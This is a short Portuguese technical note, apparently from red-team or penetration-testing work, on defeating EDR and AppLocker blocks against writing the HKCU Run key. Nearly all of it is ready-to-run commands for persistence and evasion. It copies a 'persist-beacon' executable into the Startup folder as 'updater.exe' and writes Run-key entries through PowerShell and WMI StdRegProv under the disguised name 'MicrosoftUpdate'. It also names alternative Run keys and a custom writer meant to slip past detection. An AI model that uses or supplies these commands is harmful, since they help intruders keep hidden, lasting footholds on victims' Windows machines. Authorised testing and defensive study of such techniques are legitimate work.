HKCU Run é escrita de usuário (não precisa admin). Acesso negado aí = bloqueio comportamental (EDR/CrowdStrike IOA em Run key) ou AppLocker/policy no reg.exe.

Triagem (1 comando): testa se reg.exe funciona em chave neutra:

reg add "HKCU\Software\Test123" /v a /d b /f
Funciona → EDR bloqueia especificamente Run key (IOA de persistência).
Falha também → reg.exe bloqueado por completo (AppLocker/policy).
Bypass (ranked):

Startup Folder (T1547.001, sem registry) — mais confiável:
Copy-Item C:\Users\Public\pt-persist-beacon.exe "$env:APPDATA\Microsoft\Windows\Start Menu\Programs\Startup\updater.exe"
Mas Startup não passa arg -beacon → usar .cmd/.lnk wrapper com -beacon.

PowerShell API em vez de reg.exe:
Set-ItemProperty -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run" -Name "MicrosoftUpdate" -Value "%LOCALAPPDATA%\Microsoft\WindowsApps\updater.exe -beacon" -Type ExpandString
WMI StdRegProv (evita reg.exe):
Invoke-CimMethod -Namespace root/default -ClassName StdRegProv -MethodName SetStringValue -Arguments @{ hDefKey=[uint32]2147483649; sSubKeyName="Software\Microsoft\Windows\CurrentVersion\Run"; sValueName="MicrosoftUpdate"; sValue="%LOCALAPPDATA%\Microsoft\WindowsApps\updater.exe -beacon" }
Chave alternativa: HKCU\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer\Run (ainda honrada pelo explorer) ou RunOnce.
Writer próprio (RegSetValueExW via binário compilado) — evade IOA de reg.exe, mas EDR ainda vê o valor novo via telemetria de registry.
